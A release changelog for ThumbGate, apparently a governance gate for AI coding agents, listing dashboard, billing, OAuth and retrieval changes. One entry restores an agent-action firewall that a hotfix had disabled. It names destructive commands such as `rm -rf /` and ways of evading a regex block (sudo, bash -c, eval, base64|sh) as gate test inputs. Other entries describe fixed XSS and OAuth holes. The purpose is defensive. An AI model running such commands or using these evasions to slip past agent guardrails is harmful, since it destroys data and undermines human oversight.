- [#2592](https://github.com/IgorGanapolsky/ThumbGate/pull/2592) [`2d887de`](https://github.com/IgorGanapolsky/ThumbGate/commit/2d887de30dc6a1ed02769164f9340a7831fd2f4f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add animated demo GIF to homepage hero; web asset only.

- [#2593](https://github.com/IgorGanapolsky/ThumbGate/pull/2593) [`ec21c78`](https://github.com/IgorGanapolsky/ThumbGate/commit/ec21c784727cfc91812aaaa8a93ec3c6568f077e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add homepage section answering 'why not write my own hooks'; web copy only.

- [#2595](https://github.com/IgorGanapolsky/ThumbGate/pull/2595) [`41299ac`](https://github.com/IgorGanapolsky/ThumbGate/commit/41299acb1243611481083cba5a13e494fda944c5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add /compare/snowflake-cortex-agents comparison page and seo-gsd supporting entries.

- [#2596](https://github.com/IgorGanapolsky/ThumbGate/pull/2596) [`e2df6f8`](https://github.com/IgorGanapolsky/ThumbGate/commit/e2df6f82a478d27bb3015f59cebb8feb507be322) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Clarify README local-first retrieval wording to remove overclaim; docs-only, no behavior change.

- [#2640](https://github.com/IgorGanapolsky/ThumbGate/pull/2640) [`a2864e4`](https://github.com/IgorGanapolsky/ThumbGate/commit/a2864e487307272f0d4eefcc097c4f9deaaf17b5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add vLLM serving guardrails positioning for self-hosted model-routing rollouts.

- [#2654](https://github.com/IgorGanapolsky/ThumbGate/pull/2654) [`155d86d`](https://github.com/IgorGanapolsky/ThumbGate/commit/155d86da09fde90c5f347a9553d57a2faa08e8c9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Patch worker development dependencies to remove npm audit findings and add CI/Dependabot coverage for worker dependency vulnerabilities.

- [#2790](https://github.com/IgorGanapolsky/ThumbGate/pull/2790) [`c11d1f4`](https://github.com/IgorGanapolsky/ThumbGate/commit/c11d1f4e927397dc7efbce7d933c76e2b22d3bf4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Security: complete HTML-attribute escaping to close reflected XSS (CodeQL js/reflected-xss [#252](https://github.com/IgorGanapolsky/ThumbGate/issues/252)). `escapeHtmlAttribute()` now escapes single quotes and backticks in addition to `& " < >`, so a `?email` search param reflected into the checkout page's `value="..."` attribute can no longer break out of the attribute context (and CodeQL recognizes it as a full sanitizer). Adds `tests/xss-checkout-escape.test.js`.

## 1.27.6

### Patch Changes

- [#2505](https://github.com/IgorGanapolsky/ThumbGate/pull/2505) [`4c24b82`](https://github.com/IgorGanapolsky/ThumbGate/commit/4c24b820862606f854e3998c475ec71a34e47b43) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix /checkout/pro zombie sessions: require customer_email on POSTs. The earlier 401 fix unblocked POST traffic, but 3 of 4 fresh POST-flow sessions then reached Stripe with customer_email=null, creating un-recoverable zombie sessions (no email = no recovery campaign possible). Now POSTs without a customer_email query param fall through to the email-capture interstitial instead of auto-confirming. GET-with-confirm=1 behavior is unchanged.

- [#2510](https://github.com/IgorGanapolsky/ThumbGate/pull/2510) [`1d51f56`](https://github.com/IgorGanapolsky/ThumbGate/commit/1d51f560793d05b441510c62284dab174ebb1200) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - dashboard: make "Chat with your data" intent-aware (lists, time windows, real listings)

  The local-first chat ([#2501](https://github.com/IgorGanapolsky/ThumbGate/issues/2501)) routed every question to one of 5 canned per-topic
  paragraphs — so "how many gates are activated today?" and "what mistakes were
  blocked today?" both returned the same `Active gates: N. Blocked: M.` line.
  Two underlying bugs:
  1. Classifier order — `/block/` hijacked "what **mistakes were blocked** today" into
     the gates topic. Feedback-specific words ("mistake", "lesson", "feedback",
     "thumbs", "negative", "positive", "wins", "what went wrong") now run FIRST.
  2. Section answers ignored intent — "what" got the same line as "how many", and
     "today" was never filtered. Now the section builder parses intent
     (`wantsList` vs count, `windowMs`: today/yesterday/this-week/this-month) and
     reads the feedback log directly to list real mistakes/wins for the requested
     window, instead of a canned all-time count.

  Examples that now answer distinctly (all still local, no cloud):
  - "how many mistakes today?" → `Feedback today: 3 (1 positive, 2 negative).`
  - "what mistakes today?" → enumerated list of today's negative contexts.
  - "show me wins this week" → enumerated list of positive entries from 7d.
  - "what gates do we have?" → enumerated list of active gates with severity.

- [#2505](https://github.com/IgorGanapolsky/ThumbGate/pull/2505) [`4c24b82`](https://github.com/IgorGanapolsky/ThumbGate/commit/4c24b820862606f854e3998c475ec71a34e47b43) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix dashboard "Chat with your data" for keyless local installs: the exact metric question "how many mistakes were prevented today?" is now covered by the local-data regression test with every cloud/model env var removed, and the dashboard copy no longer implies Gemini/Perplexity keys are required for local answers.

- [#2505](https://github.com/IgorGanapolsky/ThumbGate/pull/2505) [`4c24b82`](https://github.com/IgorGanapolsky/ThumbGate/commit/4c24b820862606f854e3998c475ec71a34e47b43) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Improve local-first dashboard chatbot to answer specific queries like "what mistakes did I make?" or "what mistakes were blocked today?" by scanning the local feedback log and listing the 5 most recent mistakes/actions instead of returning a generic summary.

- [#2507](https://github.com/IgorGanapolsky/ThumbGate/pull/2507) [`3e6ccb4`](https://github.com/IgorGanapolsky/ThumbGate/commit/3e6ccb4349511346611c29c979974989626cd3f1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(mcp): stdio server self-exits on stdin EOF/close

  stdio MCP server (adapters/mcp/server-stdio.js) now listens to stdin 'end' and 'close' events to exit the process with code 0 when the client disconnects. This prevents orphaned serve processes from accumulating on the host system.

- [#2512](https://github.com/IgorGanapolsky/ThumbGate/pull/2512) [`deb3355`](https://github.com/IgorGanapolsky/ThumbGate/commit/deb3355ea3a2a86444e335c686014a022c3a7f98) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fail closed when live Stripe webhook processing is enabled without `STRIPE_WEBHOOK_SECRET`; unsigned webhook parsing is now test-only opt-in.

## 1.27.3

### Patch Changes

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a public Agentic.ai ownership verification route so ThumbGate can be submitted to the Agentic.ai directory and measured with UTM-tagged referral traffic.

- [#2476](https://github.com/IgorGanapolsky/ThumbGate/pull/2476) [`7f927a4`](https://github.com/IgorGanapolsky/ThumbGate/commit/7f927a48b7f8c75736e17cbfde70561c6514ecec) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix /checkout/pro 401 leak: extend route guard to accept POST in addition to GET/HEAD so prospective customers whose forms or fetch() calls land via POST no longer hit the API-key auth gate. Plausible audit (2026-06-04) showed 270 "Checkout Pro Viewed" → 69 "Email Submitted" → 0 paid because POST returned HTTP 401 to every non-API-key visitor. Query params still drive Stripe session creation; POST bodies are ignored harmlessly.

  Also ship a public /about page with schema.org/Person JSON-LD and sameAs links (GitHub, LinkedIn, dev.to, Upwork, Hugging Face, X) to close the LLM-discoverability gap identified in the 2026-06-04 GEO audit — thumbgate.ai has crawl authority but Igor was previously footer-only on his own primary domain.

- [#2499](https://github.com/IgorGanapolsky/ThumbGate/pull/2499) [`5097dbb`](https://github.com/IgorGanapolsky/ThumbGate/commit/5097dbbbfcc3d4b7120a72b06973d83242c67ca0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - ci: cap Actions artifact retention at 7 days

  14 workflows uploaded CI artifacts (proof reports, coverage, bundles, deploy
  logs, release notes) with no `retention-days`, so they kept GitHub's 90-day
  default. Combined with high push/PR/merge-queue velocity, that filled the
  account's 0.5 GB Actions storage. Set `retention-days: 7` on every artifact
  upload so storage no longer accumulates. CI/PR debugging keeps a week of
  artifacts; nothing else changes.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Document the exact Codex Desktop marketplace modal fields for the ThumbGate plugin and explain why OpenAI-only filtering hides third-party marketplace entries.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Clarify the Codex plugin install UX: make CLI setup the primary path, label the release zip as a review/offline/manual marketplace artifact, and document the Codex Desktop plugin install caveat.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Tighten the Codex plugin listing around the repeat-blocking thumbs-down workflow and keep CLI-first install guidance ahead of the portable zip bundle.

- [#2498](https://github.com/IgorGanapolsky/ThumbGate/pull/2498) [`d978bef`](https://github.com/IgorGanapolsky/ThumbGate/commit/d978bef234263ea01a4eeb36c858c133b61c3efe) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Make `thumbgate-dashboard` and `thumbgate dashboard --open` start the local dashboard API before opening the browser.

- [#2501](https://github.com/IgorGanapolsky/ThumbGate/pull/2501) [`081454f`](https://github.com/IgorGanapolsky/ThumbGate/commit/081454fbcedb2920b46abc6e5e18dff675f52dc0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - dashboard: "Chat with your data" is local-first, not Gemini

  The dashboard chat panel routed every question through Gemini RAG over lessons
  only — so it depended on the cloud (contradicting ThumbGate's local-first thesis)
  and couldn't answer factual questions like "how many mistakes were blocked
  today?" (block counts live in gate/feedback telemetry, not lessons).

  `/v1/chat` now answers data/metric questions (gates, blocks, feedback, token
  savings, team) DETERMINISTICALLY from this install's own dashboard data — no
  cloud, no LLM, no API key. Only open-ended questions fall through to lesson
  retrieval + the user's configured LOCAL model; a BYO cloud key is optional. When
  no model is configured, open-ended questions still get a local answer instead of
  a hard "no_api_key" failure. Dashboard subtitle updated to say answers are local.

- [#2495](https://github.com/IgorGanapolsky/ThumbGate/pull/2495) [`dd16fd0`](https://github.com/IgorGanapolsky/ThumbGate/commit/dd16fd0ab2587afd66928d6e25f2cf94403dce9e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Remove a regex hotspot from local Governed Data Chat endpoint normalization.

- [#2475](https://github.com/IgorGanapolsky/ThumbGate/pull/2475) [`aa9ae35`](https://github.com/IgorGanapolsky/ThumbGate/commit/aa9ae35a4e56efb97d35b73a0a968796948266e8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Share deploy-scope evidence between the Railway deploy workflow and the post-merge verifier so non-runtime skips cannot mask a deploy that actually ran.

- [#2469](https://github.com/IgorGanapolsky/ThumbGate/pull/2469) [`0e00194`](https://github.com/IgorGanapolsky/ThumbGate/commit/0e001941b84d1dccb1ee2b249534c757013478c5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix Playwright E2E: `dashboard-page-clickability` expected `'Gemini API key configured'` but the Perplexity-hybrid dashboard reworded the success banner to `'✓ Key validated. Hybrid (Perplexity/Gemini) supported for chat with your data.'` Test now matches the stable `'Key validated'` substring (with fallback to the old copy) so future banner tweaks don't break it. Unblocks PR [#2463](https://github.com/IgorGanapolsky/ThumbGate/issues/2463) + [#2464](https://github.com/IgorGanapolsky/ThumbGate/issues/2464) from the pre-existing E2E failure on main.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix Codex CI blockers by restoring the literal Local Pro dashboard bootstrap message and replacing risky `gh api` PR-create regex detection with bounded token parsing.

- [#2447](https://github.com/IgorGanapolsky/ThumbGate/pull/2447) [`cb824a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/cb824a660e4a7db2e48d8b65ba5358b598b4cd96) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a non-blocking Gitar review pilot configuration: ThumbGate-specific `.gitar/review/` rules, an approval policy that prevents Gitar-only auto-approval on high-risk surfaces, a pilot runbook, and regression tests that keep the review-to-ThumbGate lesson loop documented.

- [#2468](https://github.com/IgorGanapolsky/ThumbGate/pull/2468) [`f46d76b`](https://github.com/IgorGanapolsky/ThumbGate/commit/f46d76b574287cb3b55add4fbd999ddfa533df41) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - content(seo): add /guides/govern-claude-for-legal-agents

  Buyer-intent guide riding Anthropic's "Claude for Legal has 90+ agents" launch.
  Positions ThumbGate as the governance layer that gates those agents' side effects
  (send/file/write) at the tool-call boundary, in the firm's own tenant, with a
  SIEM-exportable audit trail. Complementary framing (governs, does not replace);
  no overclaim (design-partner pilot, not turnkey). Server-rendered via seo-gsd
  spec; linked from the landing compare-guides section.

- [#2488](https://github.com/IgorGanapolsky/ThumbGate/pull/2488) [`9b1f7d3`](https://github.com/IgorGanapolsky/ThumbGate/commit/9b1f7d3c37ddaf1050f88d397068d782f754a7d0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - site: landing-page plan clarity + retire Team from the primary buyer surfaces (Free / Pro / Enterprise)

  The landing page made buyers infer plan differences from long cards, still sold a
  retired Team tier, and the README contradicted the enforced free-tier limits.
  - **Landing page comparison matrix** — adds an at-a-glance Free / Pro / Enterprise
    table to `public/index.html` so buyers see plan differences without parsing cards.
  - **Free / Pro / Enterprise** — retires the Team tier across the primary buyer
    surfaces (landing page, `/pricing`, guide, compare, pro, README, COMMERCIAL_TRUTH,
    product-hunt kit, docs landing) and the CLI/dashboard upgrade messaging
    (`commercial-offer`, `rate-limiter`, `pro-features`, `org-dashboard`). "Regulated"
    folds into the Enterprise contact-sales tier (audit trail, VPC/SSO, regulatory
    templates + shared lesson DB / org dashboard / shared enforcement).
  - **Consistent, truthful free-tier limits** — README/cards/matrix now all state what
    `scripts/rate-limiter.js` actually enforces (5 captures/day, 25 total, 3 active
    rules), replacing stale "unlimited captures / 5 rules" copy.
  - **Drift guards** — `check-congruence` now requires Enterprise + forbids the retired
    `$49/seat` anchor on buyer surfaces (regex tightened to catch markup-split prices);
    a new `public-landing` test pins the matrix + enforced free-tier numbers.

  Deliberately scoped: the dormant Team Stripe price ID / seat-checkout plumbing
  (`billing.js`, `metered-billing.js`) and a long tail of deep content pages
  (`public/guides/*`, `public/learn/*`, `llm-context.md`, `compare/agentix-labs.html`)
  still reference Team and are a separate follow-up — they are invisible to the primary
  pricing flow and do not break CI.

- [#2489](https://github.com/IgorGanapolsky/ThumbGate/pull/2489) [`204f084`](https://github.com/IgorGanapolsky/ThumbGate/commit/204f084bb97cf564fc6c2a4f80fa7f36de408e92) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Move the Enterprise dashboard chatbot away from Dialogflow-first framing to a local/open-source Governed Data Chat path. `/v1/chat` now accepts `THUMBGATE_LOCAL_LLM_ENDPOINT` / `THUMBGATE_LOCAL_LLM_MODEL` for OpenAI-compatible local models, augments lesson retrieval with optional LanceDB vector matches, and exposes `/v1/enterprise/data-chat/*` as the primary enterprise status/chat API while retaining legacy `/dialogflow/*` aliases.

- [#2494](https://github.com/IgorGanapolsky/ThumbGate/pull/2494) [`1f3622f`](https://github.com/IgorGanapolsky/ThumbGate/commit/1f3622f12c87d4d3021b53e7db7ab7cbb6304a61) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - gtm: OSS PR opportunity scout now covers the MCP ecosystem (our [#1](https://github.com/IgorGanapolsky/ThumbGate/issues/1) community)

  The scout mapped only npm dependencies to upstream repos, so it structurally
  missed the Model Context Protocol — even though ThumbGate _is_ an MCP server and
  MCP authors are its exact buyers. Added a strategic-ecosystem path that always
  scouts `modelcontextprotocol/typescript-sdk` and `modelcontextprotocol/servers`
  (de-duped against package.json), scores them as a top opportunity, and uses a
  truthful outreach line ("building ThumbGate as an MCP server") instead of falsely
  claiming we import the SDK. Regenerated the committed opportunity plan.

- [#2455](https://github.com/IgorGanapolsky/ThumbGate/pull/2455) [`3425330`](https://github.com/IgorGanapolsky/ThumbGate/commit/3425330f5287e17869fb3ef44c53e38c656f11c2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Surface the Enterprise tier on the pricing page. The README + adapters/gcp already promise Enterprise (Vertex AI / VPC gating, regulatory gate templates, audit export, SLA) but pricing.html only showed Free/Pro/Team. Adds a full-width Enterprise contact-sales band below the three self-serve tiers (layout-safe). Copy is scoped to what ships — Vertex routing via `npx thumbgate setup-vertex` — and deliberately does not claim a live Dialogflow CX agent.

- [#2460](https://github.com/IgorGanapolsky/ThumbGate/pull/2460) [`96650c4`](https://github.com/IgorGanapolsky/ThumbGate/commit/96650c47d99adf60eb7ee656d489b79c8c4be05d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(gates): rebaseGlobsToRepoRoot handles repoPath with a trailing slash

  `rebaseGlobsToRepoRoot` used `normalizePosix(repoPath)`, which preserved a
  trailing slash and produced malformed rebased globs (e.g. `repo//**`) when a
  task scope was set with a `repoPath` ending in `/`. Switched to
  `normalizeGlob(repoPath)` so task-scope edit-boundary globs resolve correctly
  regardless of trailing slash. (Addresses the edge case flagged on [#2454](https://github.com/IgorGanapolsky/ThumbGate/issues/2454).)

- [#2477](https://github.com/IgorGanapolsky/ThumbGate/pull/2477) [`e47a36b`](https://github.com/IgorGanapolsky/ThumbGate/commit/e47a36ba983a7dcfb4e324e691d2367c66b5247b) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(enforcement): restore the firewall — warn+audit by default, strict opt-in for hard-block

  The 2026-06-03 hotfix bypassed ALL enforcement by default (gate-check approved every
  action, shipped to npm), so the firewall never fired. Restored with an honest posture
  (CEO decision 2026-06-04):
  - `bin/cli.js`: the blanket bypass is now an explicit escape hatch only
    (`THUMBGATE_HOTFIX_BYPASS=1`); enforcement runs by default.
  - `gates-engine.js` `applyEnforcementPosture`: WARN + AUDIT by default — every gate still
    fires and is logged, but deny/approve downgrade to `warn` so legitimate work is never
    hard-blocked. We deliberately do NOT use a regex "catastrophic floor" to hard-block
    destructive commands: it is unwinnable (sudo / bash -c / find -exec / eval / base64|sh
    all evade it) and gives false confidence.
  - HARD enforcement is the explicit opt-in `THUMBGATE_STRICT_ENFORCEMENT=1`, which keeps the
    engine's FULL gate set — its high-risk-command gates catch prefixed/obfuscated forms
    (e.g. `sudo rm -rf /`) far better than any single regex.
  - Secret exfiltration and the security-vulnerability scan hard-deny on their own paths
    before this runs, so irreversible data-leak / supply-chain risks stay blocked regardless.

  Verified by real gate-check: default → `rm -rf /`, `sudo rm -rf /`, git-commit-mentioning-
  rm-rf all WARN (none hard-blocked); `THUMBGATE_STRICT_ENFORCEMENT=1` → `rm -rf /` AND
  `sudo rm -rf /` DENY; `THUMBGATE_HOTFIX_BYPASS=1` → approve. Suites: gates-engine 168/0,
  cli 93/0, enforcement-teeth 38/0.

- [#2470](https://github.com/IgorGanapolsky/ThumbGate/pull/2470) [`375f821`](https://github.com/IgorGanapolsky/ThumbGate/commit/375f82176265bf086ceb323313ed3a11503f0f67) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Stabilize the workflow sentinel branch-contract path and make IDE marketplace publishing skip external publication when optional marketplace tokens are absent, while preserving packaged VSIX proof.

- [#2467](https://github.com/IgorGanapolsky/ThumbGate/pull/2467) [`1904f32`](https://github.com/IgorGanapolsky/ThumbGate/commit/1904f32e0e1a534851974c2d44f8a0c53c1c6a78) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - skill: add thumbgate-brand-voice authoring skill

  Repo-internal skill (not bundled to npm) that makes ThumbGate-facing copy
  on-brand: direct, technical, honest, anti-hype. Adapts the contrast-based
  "Claude brand skill" method (good / too-far / too-flat rewrites) into
  brand-foundation, voice-and-tone, content-formats, and a SKILL.md orchestrator.
  Codifies the no-overclaim rule and the "mistakes not malice" reframe so social,
  landing, README, and outreach copy stop sounding generic.

## 1.27.1

### Patch Changes

- a6cd753: Fix tool-level lockout loop by excluding automated gate blocks/warnings from negative feedback counts and ensuring only negative signal entries from attributed feedback are processed.

## 1.27.0

### Minor Changes

- [#2429](https://github.com/IgorGanapolsky/ThumbGate/pull/2429) [`7250e74`](https://github.com/IgorGanapolsky/ThumbGate/commit/7250e74c5353cd9611aaba09b5951b13f41bfb05) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `thumbgate brain` — build an agent-readable "context brain" for your repo.

  `npx thumbgate brain [--write] [--json] [--limit=N]` consolidates ThumbGate's institutional memory — captured lessons, prevention rules, active gates, and the project's agent-instruction files — into a single, **deterministic**, versioned artifact a coding agent should read _before_ acting. `--write` saves it to `.thumbgate/BRAIN.md` (commit it; point `CLAUDE.md`/`AGENTS.md` at it so every Claude Code, Codex, Cursor, or Gemini CLI session boots with the repo's memory loaded). Composes the existing `explore-subcommands` primitives — no new runtime dependencies. Registered in the command schema and `help all`; covered by 4 new CLI tests. Also adds a README "Context Brain" section and an AEO article (`docs/articles/context-brain-for-coding-agents.md`).

- [#2449](https://github.com/IgorGanapolsky/ThumbGate/pull/2449) [`9798ac2`](https://github.com/IgorGanapolsky/ThumbGate/commit/9798ac2b424e7d42d70d37b672ac2daf077535b0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add **"Chat with your data"** to the local dashboard. A new chat panel lets you ask natural-language questions about this install's captured ThumbGate data — your lessons, mistakes, and prevention rules — and get answers grounded _only_ in your retrieved data (RAG), with cited sources.
  - New `scripts/dashboard-chat.js`: retrieves the most relevant lessons for the question and asks Gemini to answer using only that context (no hallucinated facts; cites lesson numbers).
  - New `POST /v1/chat` endpoint in the API server.
  - Chat panel in `public/dashboard.html` (input + cited answers).
  - Enabled by `GEMINI_API_KEY` (`npx thumbgate setup-vertex --write`); degrades to a clear "configure your key" message when unset. This is the in-product enterprise "chat with your governed data" experience.

- [#2419](https://github.com/IgorGanapolsky/ThumbGate/pull/2419) [`2827e56`](https://github.com/IgorGanapolsky/ThumbGate/commit/2827e5643b083da07cfc1a9af3bc496b954e3281) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `thumbgate feedback-self-test` and the `thumbgate dogfood` alias to prove feedback capture is wired before agents claim thumbs signals are being stored.

  The command captures a synthetic thumbs signal, verifies both `feedback-log.jsonl` and `memory-log.jsonl`, uses an isolated test store by default, and supports `--persist` when intentionally dogfooding the active project store. The Codex onboarding prompt now points first-time users to this short proof command instead of a long multi-flag capture example.

- [#2407](https://github.com/IgorGanapolsky/ThumbGate/pull/2407) [`2c1e43e`](https://github.com/IgorGanapolsky/ThumbGate/commit/2c1e43e8f2bd3294b4437b84389d07b10da5057f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Make the MCP OAuth flow actually authenticate, and add a read-only reviewer credential.

  Previously the consent-screen `api_key` was stored as the token's bound key but never
  validated, so any client completing dynamic registration + PKCE received a working token
  and could execute `/mcp` tools (including write tools) against shared server state.
  - **Authorize now validates the key.** When ThumbGate keys are configured (production),
    the consent key must match a configured admin / operator / reviewer key, or the
    request is rejected (`access_denied`). In insecure/dev mode (no keys configured) any
    non-empty key is still accepted, preserving local development.
  - **`THUMBGATE_REVIEWER_KEY`** — a dedicated, independently-revocable, **read-only**
    credential. Tokens bound to it may only invoke `readOnlyHint: true` tools; write tools
    return an error. Safe to share with a directory reviewer without granting mutation
    rights or exposing the operator key.

- [#2392](https://github.com/IgorGanapolsky/ThumbGate/pull/2392) [`1f3d174`](https://github.com/IgorGanapolsky/ThumbGate/commit/1f3d1743b54add309d6aeb32267956bf9be09604) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - OAuth 2.1 (PKCE) for the remote MCP connector — full, tested flow + authenticated tool execution.

  The Claude Connectors Directory requires OAuth 2.0 for authenticated services, and
  the hosted /mcp endpoint was previously discovery-only (it listed tools but executed
  none, returning -32601). This adds the complete authorization flow AND wires
  authenticated tool execution over HTTP.
  - `scripts/mcp-oauth.js` — RFC 9728/8414 metadata, RFC 7591 dynamic client
    registration, RFC 7636 PKCE-S256 auth-code grant, RFC 8707 resource-indicator +
    token audience validation, token issue/validate with TTLs. 11 unit tests.
  - `src/api/server.js` — serves the two discovery docs and the `/oauth/register`,
    `/oauth/authorize` (consent + code), `/oauth/token` endpoints; executes authenticated
    `tools/call` (via the shared stdio `callTool`); 401s unauthenticated calls with a
    RFC 9728 `WWW-Authenticate` pointing at the protected-resource metadata. Auth accepts
    an audience-bound OAuth token OR an exact operator/admin key (never "any bearer").
  - End-to-end test (`tests/mcp-oauth-flow.test.js`): register → authorize → token →
    authenticated tools/call returning a real result; garbage token → 401. Passing.

  KNOWN LIMITATION (tracked, not in this PR): `callTool` runs on the server's local
  feedback DB, so the hosted connector is single-tenant. Production needs per-user data
  scoping keyed to the OAuth-bound key.

- [#2388](https://github.com/IgorGanapolsky/ThumbGate/pull/2388) [`6c92c35`](https://github.com/IgorGanapolsky/ThumbGate/commit/6c92c3582fce287fffea066646cc2fdacac819ac) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Trustworthy revenue predictions: Bayesian credible intervals on the forecast.

  `predictive-insights` previously emitted a point revenue forecast plus an ad-hoc
  confidence heuristic (`log1p(sampleVolume)/log1p(40)`) — a number you couldn't
  defend to a buyer. It now also emits a **Bayesian beta-binomial credible range**
  (reusing the existing `scripts/conversion-rate-stats.js` posterior), so the forecast
  is honest about uncertainty: with little funnel data the interval is wide; as N grows
  it tightens toward the empirical rate.

  `revenueForecast` gains (purely additive — the existing `predictedBookedRevenueCents`,
  `confidence`, and `band` are unchanged, so dashboards/tests keep working):
  - `range: { lowCents, expectedCents, highCents }` — booked-revenue at the 90% credible bounds.
  - `rateCredibleInterval: { lower, expected, upper, level, basis, sampleSize }` — the
    posterior interval on the conversion rate and which funnel path it used
    (checkout→paid when checkout data exists, else visitor→paid).
  - `statisticalConfidence` — `1 − intervalWidth`, a data-grounded confidence (narrower
    interval ⇒ higher confidence) distinct from the legacy heuristic.

  New `revenueCredibleRange()` export. Degrades to a point estimate if the stats layer
  errors — never throws into the forecast.

- [#2380](https://github.com/IgorGanapolsky/ThumbGate/pull/2380) [`94728d2`](https://github.com/IgorGanapolsky/ThumbGate/commit/94728d2270d9ef8188a9b3b50f591559a3ebf848) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Real semantic RAG in the per-action gating hot path.

  The "learn from the past" core is now literally semantic. Previously the per-action
  lesson retrieval that gates tool calls was _commented_ "semantically-relevant" but
  ran purely lexical scoring (token overlap + bigram Jaccard + BM25); the embedding /
  LanceDB vector store existed only for storage. The async gate path (`runAsync`) now
  uses **hybrid dense + sparse retrieval**: lexical ranking ⊕ embedding-similarity
  ranking → Reciprocal Rank Fusion (k=60) → existing cross-encoder rerank → top-K.

  This surfaces past mistakes that share no keywords with the current action
  (paraphrase / synonym / different file path) — recall lexical matching cannot give —
  so agents are warned about semantically-related failures before executing.
  - New `scripts/lesson-embedding-index.js`: cached dense index (vectors keyed by
    `id + sha256(text)`, persisted to `lesson-embeddings.json`; only the query is embedded
    per call, only new/changed lessons re-embed). Reuses `vector-store.embed`
    (Gemini → local transformers → stub) — no new dependency.
  - New `retrieveRelevantLessonsAsync` + `reciprocalRankFusion` in `scripts/lesson-retrieval.js`.
  - `gates-engine` gains `buildRelevantLessonContextAsync`, wired into `runAsync`.
  - Honest degradation: when no real embedder is available (or embedding errors), the
    path returns the identical pure-lexical result. No fabricated vectors, no regression
    to the synchronous `run()` path.

- [#2289](https://github.com/IgorGanapolsky/ThumbGate/pull/2289) [`b5a26ae`](https://github.com/IgorGanapolsky/ThumbGate/commit/b5a26ae25349f41c31045d94b5232fb9574219d7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(ul): silent-failure clustering is now ON by default (was opt-in)

  The silent-failure clustering candidate source shipped behind
  `THUMBGATE_SILENT_FAILURE_CLUSTERING=1` in PR [#2285](https://github.com/IgorGanapolsky/ThumbGate/issues/2285). The whole point of
  that work was to cover the case where users don't manually give
  thumbs-down on failed tool calls — but leaving it opt-in meant the
  users who needed it most (the ones who never set environment variables)
  never got the benefit.

  Flipped to default-ON. Opt out via:
  - `THUMBGATE_SILENT_FAILURE_CLUSTERING=0` (or `false` / `off` / `no`)
  - `NODE_ENV=test` (auto-opted-out so test runs stay deterministic)

  Back-compat: users who already set `THUMBGATE_SILENT_FAILURE_CLUSTERING=1`
  remain enabled (no-op for them).

  Bounded-risk rationale: silent-failure candidates flow through the
  existing `meta-agent-loop.js` fp-rate eval — they cannot auto-promote
  to real gates without passing the same precision/recall thresholds as
  LLM-generated candidates. Turning the candidate funnel on by default
  expands what the eval considers; it does not bypass any guardrail.

  6 new tests in `tests/silent-failure-cluster.test.js` cover default-on,
  explicit opt-out, explicit opt-in back-compat, and NODE_ENV=test
  precedence. All 37 tests pass locally.

### Patch Changes

